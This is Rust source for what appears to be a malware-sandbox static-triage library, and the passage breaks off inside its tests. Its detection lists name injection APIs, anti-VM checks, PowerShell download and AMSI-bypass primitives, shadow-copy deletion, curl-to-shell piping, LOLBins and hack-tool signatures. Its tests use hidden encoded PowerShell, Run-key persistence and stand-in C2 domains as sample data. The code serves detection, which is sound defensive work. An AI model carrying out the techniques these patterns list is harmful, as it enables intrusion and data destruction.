#![forbid(unsafe_code)]

pub mod correlation;
pub mod export;
pub mod ioc;
pub mod lnk;
pub mod pe;
pub mod report_html;
pub mod rules;
pub mod scoring;

pub use correlation::{DynamicProfile, build_dynamic_profile};
pub use export::{
    defang_indicator, merge_sarif_reports, render_all_soc_artifacts, render_attack_navigator_layer,
    render_defanged_iocs, render_iocs_json, render_iocs_jsonl, render_markdown_summary,
    render_misp_event, render_sarif_report, render_sigma_rule, render_stix_bundle,
    render_yara_rule,
};
pub use ioc::{
    DecodedPayload, ExtractedIocs, StaticIndicators, bytes_contain_ascii_ci, decode_base64,
    decode_encoded_commands, decode_obfuscated_literals, detect_crypto_constants,
    extract_static_indicators, extract_url_host, is_benign_toolchain_url,
};
pub use lnk::{LnkMetadata, parse_lnk_bytes};
pub use pe::{
    NonPeBinaryMetadata, PeImportDll, PeMetadata, PeRichEntry, PeSectionInfo,
    PeSecurityMitigations, PeVersionInfo, format_pe_timestamp, inspect_non_pe_binary_header,
    inspect_pe_bytes, shannon_entropy,
};
pub use report_html::render_html_report;
pub use rules::deobfuscate_command_line;
pub use scoring::{
    BehavioralFinding, KillChainStage, ScoreContribution, Severity, SuiteCorrelation,
    classify_mitre_tactic, compute_suite_correlation, verdict_for_score,
};

use correlation::{correlate_dynamic_sequences, detect_network_correlations};
use ioc::{collect_telemetry_iocs, decode_utf16le_or_utf8_text};
use kinedex_protocol::{EventKind, TelemetryEvent, encode_hex};
use scoring::{build_kill_chain, classify_capabilities, derive_behavioral_tags, score_findings};
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use std::collections::BTreeSet;
use std::path::Path;

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct QuarantinedArtifact {
    pub file_name: String,
    pub guest_path: String,
    pub sha256: String,
    pub size_bytes: u64,
    pub quarantine_rel_path: String,
}

const HIGH_SIGNAL_OFFENSIVE_APIS: &[&str] = &[
    "VirtualAllocEx",
    "WriteProcessMemory",
    "CreateRemoteThread",
    "NtUnmapViewOfSection",
    "SetWindowsHookEx",
    "URLDownloadToFile",
    "CryptEncrypt",
    "BCryptEncrypt",
];

const ANTI_VM_EVASION_INDICATORS: &[&str] = &[
    "VBoxService",
    "VBoxGuest",
    "SbieDll.dll",
    "vmtoolsd.exe",
    "VMwareService",
    "WINE_GET_UNIX_FILE_NAME",
    "QEMU HARDDISK",
    "CheckRemoteDebuggerPresent",
    "NtQueryInformationProcess",
    "NtSetInformationThread",
    "AddVectoredExceptionHandler",
];

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct AnalysisReport {
    pub case_id: String,
    pub sample_sha256: String,
    pub sample_size_bytes: usize,
    pub risk_score: u8,
    pub verdict: String,
    pub static_pe: Option<PeMetadata>,
    pub findings: Vec<BehavioralFinding>,
    pub iocs: ExtractedIocs,
    pub total_events: usize,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub suite_correlation: Option<SuiteCorrelation>,
    #[serde(default)]
    pub screenshots: Vec<String>,
    #[serde(default)]
    pub decoded_commands: Vec<DecodedPayload>,
    #[serde(default)]
    pub quarantined_artifacts: Vec<QuarantinedArtifact>,
    #[serde(default)]
    pub tags: Vec<String>,
    #[serde(default)]
    pub kill_chain: Vec<KillChainStage>,
    #[serde(default)]
    pub score_breakdown: Vec<ScoreContribution>,
    #[serde(default)]
    pub console_preview: Vec<String>,
    #[serde(default)]
    pub capabilities: Vec<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub static_lnk: Option<LnkMetadata>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub non_pe_binary: Option<NonPeBinaryMetadata>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub dynamic_profile: Option<DynamicProfile>,
}

/// Host-safe, read-only static triage summary produced without starting a VM.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct StaticTriageSummary {
    pub sample_name: String,
    pub sample_sha256: String,
    pub sample_size_bytes: usize,
    pub risk_score: u8,
    pub verdict: String,
    pub pe: PeMetadata,
    pub indicators: StaticIndicators,
    pub findings: Vec<BehavioralFinding>,
    pub decoded_commands: Vec<DecodedPayload>,
    pub capabilities: Vec<String>,
    pub score_breakdown: Vec<ScoreContribution>,
    #[serde(default)]
    pub tags: Vec<String>,
    #[serde(default)]
    pub kill_chain: Vec<KillChainStage>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub lnk: Option<LnkMetadata>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub non_pe_binary: Option<NonPeBinaryMetadata>,
}

impl AnalysisReport {
    /// Attach quarantined dropped artifacts and refresh capability tags cleanly.
    pub fn attach_quarantined_artifacts(&mut self, artifacts: Vec<QuarantinedArtifact>) {
        self.quarantined_artifacts = artifacts;
        if !self.quarantined_artifacts.is_empty() && !self.tags.iter().any(|t| t == "dropper") {
            self.tags.push("dropper".to_string());
            self.tags.sort();
            self.tags.dedup();
        }
    }
}

struct StaticEvaluation {
    pe: PeMetadata,
    lnk: Option<LnkMetadata>,
    non_pe_binary: Option<NonPeBinaryMetadata>,
    static_ind: Option<StaticIndicators>,
    findings: Vec<BehavioralFinding>,
    decoded_commands: Vec<DecodedPayload>,
}

fn evaluate_static_analysis(sample_bytes: &[u8]) -> StaticEvaluation {
    let pe = inspect_pe_bytes(sample_bytes);
    let mut findings = Vec::new();
    let static_ind = if sample_bytes.starts_with(b"Microsoft C/C++ MSF") {
        None
    } else {
        Some(extract_static_indicators(sample_bytes))
    };

    if pe.is_pe && pe.high_entropy_packed_hint {
        findings.push(BehavioralFinding {
            rule_id: "KDX-STAT-001".to_string(),
            title: "Yüksek Entropili / Paketlenmiş PE Yapısı".to_string(),
            mitre_technique: "T1027.002 (Software Packing)".to_string(),
            severity: Severity::Medium,
            evidence: vec![format!("file_entropy={:.2}", pe.file_entropy)],
        });
    }

    if !pe.rwx_sections.is_empty() {
        findings.push(BehavioralFinding {
            rule_id: "KDX-STAT-002".to_string(),
            title: "Hem Yazılabilir Hem Çalıştırılabilir (RWX) PE Section".to_string(),
            mitre_technique: "T1027 (Obfuscated Files or Information)".to_string(),
            severity: Severity::Medium,
            evidence: pe
                .sections
                .iter()
                .filter(|s| s.executable && s.writable)
                .map(|s| format!("section={} entropy={:.2}", s.name, s.entropy))
                .collect(),
        });
    }

    if pe.is_pe {
        let fallback_ind;
        let ind = match static_ind.as_ref() {
            Some(existing) => existing,
            None => {
                fallback_ind = extract_static_indicators(sample_bytes);
                &fallback_ind
            }
        };
        let mut hit_set: BTreeSet<String> = ind
            .suspicious_apis
            .iter()
            .filter(|api| HIGH_SIGNAL_OFFENSIVE_APIS.contains(&api.as_str()))
            .cloned()
            .collect();
        for dll in pe.imports.iter().chain(pe.delay_imports.iter()) {
            for func in &dll.functions {
                if let Some(&exact) = HIGH_SIGNAL_OFFENSIVE_APIS
                    .iter()
                    .find(|&&kw| func.eq_ignore_ascii_case(kw))
                {
                    hit_set.insert(exact.to_string());
                } else if let Some(&pref) = HIGH_SIGNAL_OFFENSIVE_APIS.iter().find(|&&kw| {
                    func.strip_suffix('A')
                        .or_else(|| func.strip_suffix('W'))
                        .is_some_and(|stem| stem.eq_ignore_ascii_case(kw))
                }) {
                    hit_set.insert(pref.to_string());
                }
            }
        }
        let offensive_hits: Vec<String> = hit_set.iter().cloned().collect();
        if offensive_hits.len() >= 2 {
            findings.push(BehavioralFinding {
                rule_id: "KDX-STAT-003".to_string(),
                title: "Yüksek Riskli Win32 / Enjeksiyon veya Kripto API İzleri".to_string(),
                mitre_technique: "T1106 (Native API)".to_string(),
                severity: Severity::Medium,
                evidence: offensive_hits.clone(),
            });
        }

        let has_alloc = hit_set.contains("VirtualAllocEx");
        let has_write = hit_set.contains("WriteProcessMemory");
        let has_exec = ["CreateRemoteThread", "QueueUserAPC", "SetThreadContext"]
            .iter()
            .any(|api| hit_set.contains(*api))
            || bytes_contain_ascii_ci(sample_bytes, b"ntcreatethreadex")
            || bytes_contain_ascii_ci(sample_bytes, b"ntqueueapcthread");
        let mut inj_or_ep_ev = Vec::new();
        if has_alloc && has_write && has_exec {
            inj_or_ep_ev.push(
                "Process injection API chain (VirtualAllocEx + WriteProcessMemory + execution)"
                    .to_string(),
            );
        }
        if pe.ep_outside_code_section {
            inj_or_ep_ev.push(format!(
                "EntryPoint outside executable section ({})",
                pe.ep_section.as_deref().unwrap_or("unmapped")
            ));
        }
        if !pe.rwx_sections.is_empty() && !pe.mitigations.dep_nx && offensive_hits.len() >= 2 {
            inj_or_ep_ev.push(format!(
                "RWX sections ({}) + DEP/NX disabled + offensive APIs",
                pe.rwx_sections.join(", ")
            ));
        }
        if !inj_or_ep_ev.is_empty() {
            findings.push(BehavioralFinding {
                rule_id: "KDX-STAT-011".to_string(),
                title: "Süreç Enjeksiyonu / Giriş Noktası (EP) Anomalisi".to_string(),
                mitre_technique: "T1055 (Process Injection)".to_string(),
                severity: Severity::High,
                evidence: inj_or_ep_ev,
            });
        }

        let external_urls: Vec<String> = ind
            .urls
            .iter()
            .filter(|u| !is_benign_toolchain_url(u))
            .cloned()
            .collect();
        if !external_urls.is_empty() {
            findings.push(BehavioralFinding {
                rule_id: "KDX-STAT-004".to_string(),
                title: "PE İçinde Gömülü Harici C2 / İndirme URL'leri".to_string(),
                mitre_technique: "T1071 (Application Layer Protocol)".to_string(),
                severity: Severity::Low,
                evidence: external_urls,
            });
        }

        let mut overlay_evidence = Vec::new();
        if pe.overlay_bytes >= 32_768 && pe.overlay_entropy >= 7.2 {
            overlay_evidence.push(format!(
                "overlay_bytes={}, overlay_entropy={:.2}",
                pe.overlay_bytes, pe.overlay_entropy
            ));
        }
        if let Some(kind) = &pe.overlay_payload_type {
            overlay_evidence.push(format!("overlay_payload={kind} ({} B)", pe.overlay_bytes));
        }
        if !overlay_evidence.is_empty() {
            findings.push(BehavioralFinding {
                rule_id: "KDX-STAT-005".to_string(),
                title: "Yüksek Entropili PE Overlay / Gömülü Yük".to_string(),
                mitre_technique: "T1027.009 (Embedded Payloads)".to_string(),
                severity: Severity::Medium,
                evidence: overlay_evidence,
            });
        }

        if let Some(hint) = &pe.masquerade_hint {
            findings.push(BehavioralFinding {
                rule_id: "KDX-STAT-012".to_string(),
                title: "İmzasız PE Kimlik / Sistem Dosyası Taklidi (Masquerading)".to_string(),
                mitre_technique: "T1036.005 (Match Legitimate Name or Location)".to_string(),
                severity: Severity::High,
                evidence: vec![hint.clone()],
            });
        }

        let mut evasion_hits = BTreeSet::new();
        for &indicator in ANTI_VM_EVASION_INDICATORS {
            if bytes_contain_ascii_ci(sample_bytes, indicator.as_bytes()) {
                evasion_hits.insert(indicator.to_string());
            }
        }
        for dll in pe.imports.iter().chain(pe.delay_imports.iter()) {
            for func in &dll.functions {
                if let Some(&matched) = ANTI_VM_EVASION_INDICATORS
                    .iter()
                    .find(|&&ind| func.eq_ignore_ascii_case(ind))
                {
                    evasion_hits.insert(matched.to_string());
                }
            }
        }
        if evasion_hits.len() >= 2 {
            findings.push(BehavioralFinding {
                rule_id: "KDX-STAT-006".to_string(),
                title: "Anti-VM / Anti-Debug Kaçınma İzleri".to_string(),
                mitre_technique: "T1497.001 (System Checks)".to_string(),
                severity: Severity::Medium,
                evidence: evasion_hits.into_iter().collect(),
            });
        }

        let mut pe_anomalies = Vec::new();
        if !pe.packer_sections.is_empty() {
            pe_anomalies.push(format!(
                "packer sections: {}",
                pe.packer_sections.join(", ")
            ));
        }
        for sec in &pe.sections {
            if sec.executable && sec.raw_size == 0 && sec.virtual_size >= 4096 {
                pe_anomalies.push(format!(
                    "empty-raw executable section: {} (vsize={})",
                    sec.name, sec.virtual_size
                ));
            }
        }
        if !pe.truncated_sections.is_empty() {
            pe_anomalies.push(format!(
                "truncated sections past EOF: {}",
                pe.truncated_sections.join(", ")
            ));
        }
        if let Some(hint) = &pe.timestomp_hint {
            pe_anomalies.push(hint.clone());
        }
        if pe.has_tls_callbacks
            && (pe.high_entropy_packed_hint
                || !pe.packer_sections.is_empty()
                || pe.timestomp_hint.is_some())
        {
            pe_anomalies
                .push("TLS Callback Directory present alongside packed/anomalous PE".to_string());
        }
        if !pe_anomalies.is_empty() {
            findings.push(BehavioralFinding {
                rule_id: "KDX-STAT-007".to_string(),
                title: "PE Anomalisi: TLS Callback / Packer / Timestomp".to_string(),
                mitre_technique: "T1027 (Obfuscated Files or Information)".to_string(),
                severity: Severity::Medium,
                evidence: pe_anomalies,
            });
        }

        if pe.is_dotnet {
            const DOTNET_OBFUSCATORS: &[&str] = &[
                "ConfuserEx",
                "SmartAssembly",
                "Babel.Obfuscator",
                ".NET Reactor",
                "Eazfuscator",
                "DeepSeaObfuscator",
            ];
            let obfuscator_hits: Vec<String> = DOTNET_OBFUSCATORS
                .iter()
                .filter(|m| bytes_contain_ascii_ci(sample_bytes, m.as_bytes()))
                .map(|m| format!("Managed .NET CLR + {m}"))
                .collect();
            if !obfuscator_hits.is_empty() {
                findings.push(BehavioralFinding {
                    rule_id: "KDX-STAT-008".to_string(),
                    title: "Korunmuş / Obfuscated .NET veya Betik Yükü".to_string(),
                    mitre_technique: "T1027 (Obfuscated Files or Information)".to_string(),
                    severity: Severity::Medium,
                    evidence: obfuscator_hits,
                });
            }
        }

        if let Some(ind) = &static_ind {
            let cipher_hits: Vec<String> = ind
                .crypto_constants
                .iter()
                .filter(|c| *c != "SHA-256 Constants")
                .cloned()
                .collect();
            if !cipher_hits.is_empty() {
                findings.push(BehavioralFinding {
                    rule_id: "KDX-STAT-010".to_string(),
                    title: "Gömülü Simetrik Şifreleme Sabiti (AES / ChaCha20)".to_string(),
                    mitre_technique: "T1486 (Data Encrypted for Impact)".to_string(),
                    severity: Severity::High,
                    evidence: cipher_hits,
                });
            }
        }
    }

    let mut decoded_commands = Vec::new();
    let lnk = if !pe.is_pe {
        parse_lnk_bytes(sample_bytes)
    } else {
        None
    };
    let non_pe_binary = if !pe.is_pe && lnk.is_none() {
        inspect_non_pe_binary_header(sample_bytes)
    } else {
        None
    };
    if let Some(lnk_meta) = &lnk {
        analyze_lnk_metadata(lnk_meta, &mut findings, &mut decoded_commands);
    } else if !pe.is_pe {
        analyze_non_pe_script(sample_bytes, &mut findings, &mut decoded_commands);
    }
    if let Some(sig_finding) = scan_static_signatures(sample_bytes) {
        findings.push(sig_finding);
    }

    StaticEvaluation {
        pe,
        lnk,
        non_pe_binary,
        static_ind,
        findings,
        decoded_commands,
    }
}

/// Pure read-only static triage on a sample (never starts a VM or writes to disk).
pub fn triage_sample(sample_name: &str, sample_bytes: &[u8]) -> StaticTriageSummary {
    let sample_sha256 = encode_hex(&Sha256::digest(sample_bytes));
    let StaticEvaluation {
        pe,
        lnk,
        non_pe_binary,
        static_ind,
        findings,
        decoded_commands,
    } = evaluate_static_analysis(sample_bytes);
    let indicators = static_ind.unwrap_or_default();
    let (risk_score, verdict, score_breakdown) = score_findings(&findings);
    let capabilities = classify_capabilities(&findings);
    let tags = derive_behavioral_tags(&findings, &decoded_commands, &[]);
    let kill_chain = build_kill_chain(&findings);
    StaticTriageSummary {
        sample_name: sample_name.to_string(),
        sample_sha256,
        sample_size_bytes: sample_bytes.len(),
        risk_score,
        verdict,
        pe,
        indicators,
        findings,
        decoded_commands,
        capabilities,
        score_breakdown,
        tags,
        kill_chain,
        lnk,
        non_pe_binary,
    }
}

/// Evaluate static PE traits + dynamic telemetry events into behavioral findings, IOCs, and risk score.
pub fn analyze_telemetry(
    case_id: &str,
    sample_sha256: &str,
    sample_bytes: &[u8],
    events: &[TelemetryEvent],
) -> AnalysisReport {
    let StaticEvaluation {
        pe,
        lnk,
        non_pe_binary,
        static_ind,
        findings,
        decoded_commands,
    } = evaluate_static_analysis(sample_bytes);
    let static_pe = Some(pe);
    let extra_mutexes = static_ind
        .as_ref()
        .map_or(&[][..], |ind| ind.mutex_and_pipe_hints.as_slice());
    let iocs = collect_telemetry_iocs(events, extra_mutexes);

    finalize_analysis_report(
        case_id.to_string(),
        sample_sha256.to_string(),
        sample_bytes.len(),
        static_pe,
        lnk,
        non_pe_binary,
        findings,
        decoded_commands,
        iocs,
        events,
        Vec::new(),
        Vec::new(),
        None,
    )
}

/// Re-evaluate an existing archived/completed run against current `rules/` (including custom rules) without re-running VM telemetry.
pub fn reevaluate_report(existing: &AnalysisReport, events: &[TelemetryEvent]) -> AnalysisReport {
    let static_findings: Vec<BehavioralFinding> = existing
        .findings
        .iter()
        .filter(|f| f.rule_id.starts_with("KDX-STAT-"))
        .cloned()
        .collect();
    let static_decoded: Vec<DecodedPayload> = existing
        .decoded_commands
        .iter()
        .filter(|d| {
            d.source == "script-static-encoded-command" || d.source == "lnk-static-encoded-command"
        })
        .cloned()
        .collect();
    let iocs = collect_telemetry_iocs(events, &existing.iocs.mutexes_and_pipes);

    let re = finalize_analysis_report(
        existing.case_id.clone(),
        existing.sample_sha256.clone(),
        existing.sample_size_bytes,
        existing.static_pe.clone(),
        existing.static_lnk.clone(),
        existing.non_pe_binary.clone(),
        static_findings,
        static_decoded,
        iocs,
        events,
        existing.screenshots.clone(),
        existing.quarantined_artifacts.clone(),
        existing.suite_correlation.clone(),
    );
    AnalysisReport {
        console_preview: existing.console_preview.clone(),
        ..re
    }
}

#[allow(clippy::too_many_arguments)]
fn finalize_analysis_report(
    case_id: String,
    sample_sha256: String,
    sample_size_bytes: usize,
    static_pe: Option<PeMetadata>,
    static_lnk: Option<LnkMetadata>,
    non_pe_binary: Option<NonPeBinaryMetadata>,
    mut findings: Vec<BehavioralFinding>,
    mut decoded_commands: Vec<DecodedPayload>,
    iocs: ExtractedIocs,
    events: &[TelemetryEvent],
    screenshots: Vec<String>,
    quarantined_artifacts: Vec<QuarantinedArtifact>,
    suite_correlation: Option<SuiteCorrelation>,
) -> AnalysisReport {
    for dc in decode_encoded_commands(events) {
        if !decoded_commands
            .iter()
            .any(|existing| existing.decoded_text == dc.decoded_text)
        {
            decoded_commands.push(dc);
        }
    }

    let extra_rules_dir = Path::new("rules");
    let loaded_rules = rules::load_rules(extra_rules_dir.is_dir().then_some(extra_rules_dir));
    findings.extend(rules::evaluate_dynamic_rules(&loaded_rules, events));
    let dynamic_profile = build_dynamic_profile(events);
    findings.extend(correlate_dynamic_sequences(
        events,
        dynamic_profile.as_ref(),
    ));

    if !decoded_commands.is_empty() {
        let synthetic_events: Vec<TelemetryEvent> = decoded_commands
            .iter()
            .map(|dc| {
                TelemetryEvent::new_now(
                    EventKind::ProcessStart,
                    dc.decoded_text.clone(),
                    kinedex_protocol::TelemetrySource::GuestAgent,
                )
            })
            .collect();
        for decoded_finding in rules::evaluate_dynamic_rules(&loaded_rules, &synthetic_events) {
            if let Some(existing) = findings
                .iter_mut()
                .find(|f| f.rule_id == decoded_finding.rule_id)
            {
                for item in decoded_finding.evidence {
                    if !existing.evidence.contains(&item) {
                        existing.evidence.push(item);
                    }
                }
            } else {
                findings.push(decoded_finding);
            }
        }
    }

    findings.extend(detect_network_correlations(&iocs, events));

    let (risk_score, verdict, score_breakdown) = score_findings(&findings);
    let kill_chain = build_kill_chain(&findings);
    let capabilities = classify_capabilities(&findings);
    let mut report = AnalysisReport {
        case_id,
        sample_sha256,
        sample_size_bytes,
        risk_score,
        verdict,
        static_pe,
        findings,
        iocs,
        total_events: events.len(),
        suite_correlation,
        screenshots,
        decoded_commands,
        quarantined_artifacts,
        tags: Vec::new(),
        kill_chain,
        score_breakdown,
        console_preview: Vec::new(),
        capabilities,
        static_lnk,
        non_pe_binary,
        dynamic_profile,
    };
    report.tags = derive_behavioral_tags(
        &report.findings,
        &report.decoded_commands,
        &report.quarantined_artifacts,
    );
    report
}

/// Pure-Rust high-confidence signature scanner (`KDX-STAT-009`) excluding PDB debug files to avoid false positives.
fn scan_static_signatures(sample_bytes: &[u8]) -> Option<BehavioralFinding> {
    if sample_bytes.len() < 32 || sample_bytes.starts_with(b"Microsoft C/C++ MSF") {
        return None;
    }
    let slice = &sample_bytes[..sample_bytes.len().min(4 * 1024 * 1024)];
    let mut hits = Vec::new();

    if bytes_contain_ascii_ci(slice, b"\\pipe\\msagent_")
        || bytes_contain_ascii_ci(slice, b"\\pipe\\msse-")
        || (bytes_contain_ascii_ci(slice, b"reflectiveloader")
            && bytes_contain_ascii_ci(slice, b"beacon.dll"))
    {
        hits.push("Signature: CobaltStrike.Beacon.PipeOrReflectiveLoader".to_string());
    }
    if (bytes_contain_ascii_ci(slice, b"gentilkiwi")
        && (bytes_contain_ascii_ci(slice, b"sekurlsa::")
            || bytes_contain_ascii_ci(slice, b"lsadump::")))
        || (bytes_contain_ascii_ci(slice, b"mimikatz")
            && bytes_contain_ascii_ci(slice, b"sekurlsa::"))
    {
        hits.push("Signature: HackTool.Win32.Mimikatz".to_string());
    }
    if bytes_contain_ascii_ci(slice, b"metsrv.dll") && bytes_contain_ascii_ci(slice, b"stdapi_") {
        hits.push("Signature: Backdoor.Metasploit.Meterpreter".to_string());
    }
    if bytes_contain_ascii_ci(slice, b"files have been encrypted")
        && (bytes_contain_ascii_ci(slice, b".onion") || bytes_contain_ascii_ci(slice, b"bitcoin"))
    {
        hits.push("Signature: Ransom.Generic.RansomNotePattern".to_string());
    }

    if hits.is_empty() {
        None
    } else {
        Some(BehavioralFinding {
            rule_id: "KDX-STAT-009".to_string(),
            title: "Yüksek Güvenilirlikli Tehdit İmzası (Statik İmza Motoru)".to_string(),
            mitre_technique: "T1027 (Obfuscated Files or Information)".to_string(),
            severity: Severity::Critical,
            evidence: hits,
        })
    }
}

fn analyze_non_pe_script(
    sample_bytes: &[u8],
    findings: &mut Vec<BehavioralFinding>,
    decoded_commands: &mut Vec<DecodedPayload>,
) {
    if !(16..=2_097_152).contains(&sample_bytes.len())
        || sample_bytes.starts_with(b"Microsoft C/C++ MSF")
    {
        return;
    }
    let printable = sample_bytes
        .iter()
        .filter(|&&b| (0x20..=0x7e).contains(&b) || matches!(b, b'\r' | b'\n' | b'\t'))
        .count();
    if printable * 100 < sample_bytes.len() * 85 {
        return;
    }
    let Ok(text) = std::str::from_utf8(sample_bytes) else {
        return;
    };
    let lower = text.to_ascii_lowercase();
    const SCRIPT_PRIMITIVES: &[&str] = &[
        "invoke-expression",
        "frombase64string",
        "downloadstring",
        "downloadfile",
        "net.webclient",
        "wscript.shell",
        "-encodedcommand",
        "-windowstyle hidden",
        "set-mppreference",
        "disablerealtimemonitoring",
        "vssadmin delete shadows",
        "activexobject",
        "msxml2.xmlhttp",
        "shell.application",
        "io.compression",
        "gzipstream",
        "deflatestream",
        "marshal]::copy",
        "amsiutils",
        "amsiinitfailed",
        "-bxor",
    ];
    let mut hits: Vec<String> = SCRIPT_PRIMITIVES
        .iter()
        .filter(|kw| lower.contains(**kw))
        .map(|kw| (*kw).to_string())
        .collect();
    if lower
        .split_whitespace()
        .any(|tok| matches!(tok, "iex" | "-enc" | "-ec"))
    {
        hits.push("iex/-enc".to_string());
    }
    if (lower.contains("curl ") || lower.contains("wget "))
        && (lower.contains("| sh") || lower.contains("| bash") || lower.contains("|sh"))
    {
        hits.push("curl/wget-pipe-shell".to_string());
        hits.push("staged-shell-execution".to_string());
    }
    if hits.len() < 2 {
        return;
    }

    findings.push(BehavioralFinding {
        rule_id: "KDX-STAT-008".to_string(),
        title: "Şüpheli Betik / Script İndirici (PS/VBS/HTA/Batch)".to_string(),
        mitre_technique: "T1059 (Command and Scripting Interpreter)".to_string(),
        severity: Severity::High,
        evidence: hits,
    });

    let ind = extract_static_indicators(text.as_bytes());
    let external_urls: Vec<String> = ind
        .urls
        .into_iter()
        .filter(|u| !is_benign_toolchain_url(u))
        .collect();
    if !external_urls.is_empty() && !findings.iter().any(|f| f.rule_id == "KDX-STAT-004") {
        findings.push(BehavioralFinding {
            rule_id: "KDX-STAT-004".to_string(),
            title: "Betik İçinde Gömülü Harici C2 / İndirme URL'leri".to_string(),
            mitre_technique: "T1071 (Application Layer Protocol)".to_string(),
            severity: Severity::Low,
            evidence: external_urls,
        });
    }

    inspect_command_text_payloads(
        text,
        "script-static-encoded-command",
        findings,
        decoded_commands,
    );
}

fn inspect_command_text_payloads(
    text: &str,
    encoded_source: &str,
    findings: &mut Vec<BehavioralFinding>,
    decoded_commands: &mut Vec<DecodedPayload>,
) {
    let deobf = deobfuscate_command_line(text);
    if let Some(clean) = &deobf
        && !decoded_commands.iter().any(|d| d.decoded_text == *clean)
    {
        decoded_commands.push(DecodedPayload {
            source: "command-deobfuscation".to_string(),
            encoded_preview: text.chars().take(64).collect(),
            decoded_text: clean.clone(),
        });
    }

    for candidate in std::iter::once(text).chain(deobf.as_deref()) {
        for lit in decode_obfuscated_literals(candidate) {
            if !decoded_commands
                .iter()
                .any(|d| d.decoded_text == lit.decoded_text)
            {
                decoded_commands.push(lit);
            }
        }
        let tokens: Vec<&str> = candidate.split_whitespace().collect();
        for pair in tokens.windows(2) {
            let flag = pair[0].to_ascii_lowercase();
            if matches!(
                flag.as_str(),
                "-encodedcommand" | "/encodedcommand" | "-enc" | "-ec"
            ) {
                let payload = pair[1].trim_matches(|c: char| matches!(c, '"' | '\'' | ';' | ')'));
                if payload.len() >= 8
                    && let Some(raw) = decode_base64(payload)
                    && let Some(decoded_text) = decode_utf16le_or_utf8_text(&raw)
                    && !decoded_commands
                        .iter()
                        .any(|d| d.decoded_text == decoded_text)
                {
                    decoded_commands.push(DecodedPayload {
                        source: encoded_source.to_string(),
                        encoded_preview: payload.chars().take(48).collect(),
                        decoded_text,
                    });
                }
            }
        }
        let urls: Vec<String> = extract_static_indicators(candidate.as_bytes())
            .urls
            .into_iter()
            .filter(|u| !is_benign_toolchain_url(u))
            .collect();
        if !urls.is_empty() && !findings.iter().any(|f| f.rule_id == "KDX-STAT-004") {
            findings.push(BehavioralFinding {
                rule_id: "KDX-STAT-004".to_string(),
                title: "Komut / Betik İçinde Gömülü Harici URL'ler".to_string(),
                mitre_technique: "T1071 (Application Layer Protocol)".to_string(),
                severity: Severity::Low,
                evidence: urls,
            });
        }
    }
}

fn analyze_lnk_metadata(
    lnk: &LnkMetadata,
    findings: &mut Vec<BehavioralFinding>,
    decoded_commands: &mut Vec<DecodedPayload>,
) {
    let raw_cmd = lnk.combined_command();
    if raw_cmd.is_empty() {
        return;
    }
    inspect_command_text_payloads(
        &raw_cmd,
        "lnk-static-encoded-command",
        findings,
        decoded_commands,
    );

    let normalized = deobfuscate_command_line(&raw_cmd).unwrap_or_else(|| raw_cmd.clone());
    let lower = normalized.to_ascii_lowercase();
    const LNK_LOLBINS: &[&str] = &[
        "powershell",
        "pwsh",
        "cmd.exe",
        "cmd /c",
        "mshta",
        "wscript",
        "cscript",
        "rundll32",
        "regsvr32",
        "certutil",
        "bitsadmin",
        "forfiles",
        "pcalua",
        "conhost",
        "curl ",
        "iex ",
        "-encodedcommand",
        " -enc ",
        "http://",
        "https://",
    ];
    let mut hits: Vec<String> = LNK_LOLBINS
        .iter()
        .filter(|kw| lower.contains(**kw))
        .map(|kw| kw.trim().to_string())
        .collect();
    if let Some(show) = &lnk.show_command
        && (show.contains("Minimized") || show.contains("Hidden"))
        && lnk.arguments.is_some()
    {
        hits.push(format!("window={show}"));
    }
    if !hits.is_empty() {
        hits.push(format!(
            "command={}",
            normalized.chars().take(180).collect::<String>()
        ));
        findings.push(BehavioralFinding {
            rule_id: "KDX-STAT-013".to_string(),
            title: "Zararlı Kısayol (LNK) Komut / LOLBin Yükü".to_string(),
            mitre_technique: "T1204.002 (Malicious File)".to_string(),
            severity: Severity::High,
            evidence: hits,
        });
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use kinedex_protocol::TelemetrySource;

    #[test]
    fn behavioral_rules_flag_powershell_and_persistence() {
        let events = vec![
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                "powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand AAAA",
                TelemetrySource::GuestEtw,
            ),
            TelemetryEvent::new_now(
                EventKind::RegistryWrite,
                r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Evil = C:\Temp\a.exe",
                TelemetrySource::GuestEtw,
            ),
            TelemetryEvent::new_now(
                EventKind::FileWrite,
                r"C:\Users\Public\Temp\drop.dll",
                TelemetrySource::GuestEtw,
            ),
            TelemetryEvent::new_now(
                EventKind::DnsQuery,
                "c2.bad.example",
                TelemetrySource::HostNetworkSink,
            ),
        ];

        let report = analyze_telemetry("case-1", &"a".repeat(64), b"MZ-test", &events);
        assert!(report.risk_score >= 80);
        assert_eq!(report.findings.len(), 5);
        assert!(report.findings.iter().any(|f| f.rule_id == "KDX-DYN-075"));
        assert_eq!(report.iocs.domains, vec!["c2.bad.example".to_string()]);
        let html = render_html_report(&report, &events);
        assert!(html.contains("T1059.001"));
    }

    #[test]
    fn extracts_ascii_utf16_urls_and_suspicious_apis() {
        let mut blob =
            b"VirtualAllocEx\0WriteProcessMemory\0https://c2.example.invalid/stage\0".to_vec();
        for ch in "CreateRemoteThread\0".encode_utf16() {
            blob.extend_from_slice(&ch.to_le_bytes());
        }
        let ind = extract_static_indicators(&blob);
        assert!(ind.suspicious_apis.contains(&"VirtualAllocEx".to_string()));
        assert!(
            ind.suspicious_apis
                .contains(&"WriteProcessMemory".to_string())
        );
        assert!(
            ind.suspicious_apis
                .contains(&"CreateRemoteThread".to_string())
        );
        assert!(ind.urls.iter().any(|u| u.contains("c2.example.invalid")));
    }

    #[test]
    fn finds_indicators_past_2000_preceding_strings_and_skips_crt_false_positives() {
        let mut blob = Vec::new();
        for i in 0..2200u32 {
            blob.extend_from_slice(format!("noise_str_{i:05}\0").as_bytes());
        }
